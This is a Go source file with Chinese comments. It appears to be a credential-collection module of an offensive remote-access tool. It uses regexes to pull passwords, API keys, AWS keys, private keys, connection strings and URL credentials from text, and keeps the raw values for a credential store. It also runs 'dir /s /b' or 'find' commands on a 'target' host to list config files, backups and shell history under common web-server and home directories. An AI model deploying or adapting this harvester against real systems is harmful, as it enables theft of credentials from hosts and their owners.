package collect

import (
	"context"
	"regexp"
	"strings"
)

// SecretRule 是一条敏感信息匹配规则。
type SecretRule struct {
	ID string
	Re *regexp.Regexp
}

var secretRules = []SecretRule{
	{"password", regexp.MustCompile(`(?i)(?:password|passwd|pwd)\s*[:=]\s*["']?([^"'\s;,]{3,})`)},
	{"secret", regexp.MustCompile(`(?i)(?:api[_-]?key|secret|access[_-]?key|client[_-]?secret|token)\s*[:=]\s*["']?([A-Za-z0-9_\-\.]{8,})`)},
	{"aws-key", regexp.MustCompile(`AKIA[0-9A-Z]{16}`)},
	{"private-key", regexp.MustCompile(`-----BEGIN [A-Z ]*PRIVATE KEY-----`)},
	{"conn-string", regexp.MustCompile(`(?i)(?:jdbc:[a-z]+://[^\s"']+|Data Source=[^;"']+;Initial Catalog=[^;"']+|Server=[^;"']+;Database=[^;"']+)`)},
	{"url-cred", regexp.MustCompile(`[a-z][a-z0-9+.-]*://([^:/@\s]+):([^@\s]+)@`)},
}

// SecretMatch 是单行里的一条命中。
type SecretMatch struct {
	Rule  string
	Line  int
	Value string // 原始值（写入凭据库）
	Text  string // 行文本（展示用，值已打码）
}

// ExtractSecrets 在文本里提取疑似凭据；值去重、单文件上限 60 条。
func ExtractSecrets(text string) []SecretMatch {
	var out []SecretMatch
	seen := map[string]bool{}
	lines := strings.Split(text, "\n")
	for i, line := range lines {
		if len(line) > 4000 {
			line = line[:4000]
		}
		for _, r := range secretRules {
			for _, m := range r.Re.FindAllStringSubmatch(line, -1) {
				val := ""
				switch r.ID {
				case "url-cred":
					val = m[1] + ":" + m[2]
					if len(m) < 3 {
						continue
					}
				default:
					if len(m) >= 2 {
						val = m[len(m)-1]
					} else {
						val = m[0]
					}
				}
				val = strings.TrimSpace(val)
				if len(val) < 3 || seen[r.ID+"|"+val] {
					continue
				}
				seen[r.ID+"|"+val] = true
				out = append(out, SecretMatch{
					Rule: r.ID, Line: i + 1, Value: val,
					Text: maskedLine(line, val),
				})
				if len(out) >= 60 {
					return out
				}
			}
		}
	}
	return out
}

func maskedLine(line, val string) string {
	if val == "" {
		return clip(line, 200)
	}
	masked := mask(val)
	line = strings.Replace(line, val, masked, 1)
	return clip(strings.TrimSpace(line), 200)
}

// ScanText 把文件内容转成扫描命中（展示用）。
func ScanText(path, text string) []ScanHit {
	var hits []ScanHit
	for _, m := range ExtractSecrets(text) {
		hits = append(hits, ScanHit{Path: path, Rule: m.Rule, Line: m.Line, Snippet: m.Text})
	}
	return hits
}

// sanitizeRoot 拒绝含 shell 元字符的目录，避免命令注入。
func sanitizeRoot(root string) string {
	root = strings.TrimSpace(root)
	if root == "" || len(root) > 200 {
		return ""
	}
	if strings.ContainsAny(root, "\"'`&|;$(){}[]<>*?\n\r\t") {
		return ""
	}
	return root
}

// FindCandidates 在目标端列出"可能是配置文件"的候选路径（不读取内容）。
// roots 为空时使用一组默认目录；结果最多 300 条。
func FindCandidates(ctx context.Context, windows bool, run Runner, roots []string) ([]string, []string) {
	if run == nil {
		return nil, []string{"执行通道不可用"}
	}
	var cleanRoots []string
	for _, r := range roots {
		if s := sanitizeRoot(r); s != "" {
			cleanRoots = append(cleanRoots, s)
		}
	}
	var warns []string
	if len(cleanRoots) > 8 {
		cleanRoots = cleanRoots[:8]
		warns = append(warns, "扫描目录过多，已只取前 8 个")
	}
	if len(cleanRoots) == 0 {
		if windows {
			cleanRoots = []string{"C:/inetpub", "C:/xampp/htdocs", "C:/phpstudy_pro/WWW", "C:/wwwroot"}
		} else {
			cleanRoots = []string{"/var/www", "/home", "/opt", "/usr/local"}
		}
		warns = append(warns, "未指定扫描目录，已使用默认 Web/用户目录")
	}
	var out string
	if windows {
		patterns := []string{"*.config", "*.ini", "*.xml", "*.json", "*.php", "*.jsp", "*.asp", "*.aspx", "*.ashx", "*.asmx", "*.cs", "*.sql", "*.ps1", "*.bat", "*.cmd", "*.properties", "*.yml", "*.yaml", "*.env", ".env", "*.txt"}
		var parts []string
		for _, r := range cleanRoots {
			for _, p := range patterns {
				parts = append(parts, r+`\`+p)
			}
		}
		out = run(ctx, `cmd /c dir /s /b `+strings.Join(parts, " ")+` 2>nul`)
	} else {
		var quoted []string
		for _, r := range cleanRoots {
			quoted = append(quoted, `'`+r+`'`)
		}
		out = run(ctx, `find `+strings.Join(quoted, " ")+` -maxdepth 5 -type f -size -262144c \( `+
			`-name '*.conf' -o -name '*.config' -o -name '*.ini' -o -name '.env' -o -name '*.env' `+
			`-o -name '*.php' -o -name '*.jsp' -o -name '*.java' -o -name '*.properties' `+
			`-o -name '*.yml' -o -name '*.yaml' -o -name '*.json' -o -name '*.xml' `+
			`-o -name '*.sh' -o -name '*.py' -o -name '*.bak' -o -name '*_history' `+
			`\) 2>/dev/null | head -n 300`)
	}
	seen := map[string]bool{}
	var paths []string
	for _, line := range strings.Split(clean(out), "\n") {
		p := strings.TrimSpace(line)
		if p == "" || seen[p] {
			continue
		}
		lower := strings.ToLower(p)
		if strings.Contains(lower, "node_modules") || strings.Contains(lower, "winsxs") ||
			strings.Contains(lower, "/proc/") || strings.Contains(lower, "/sys/") {
			continue
		}
		seen[p] = true
		paths = append(paths, p)
		if len(paths) >= 300 {
			break
		}
	}
	if len(paths) == 0 {
		warns = append(warns, "未发现候选配置文件")
	}
	return paths, warns
}
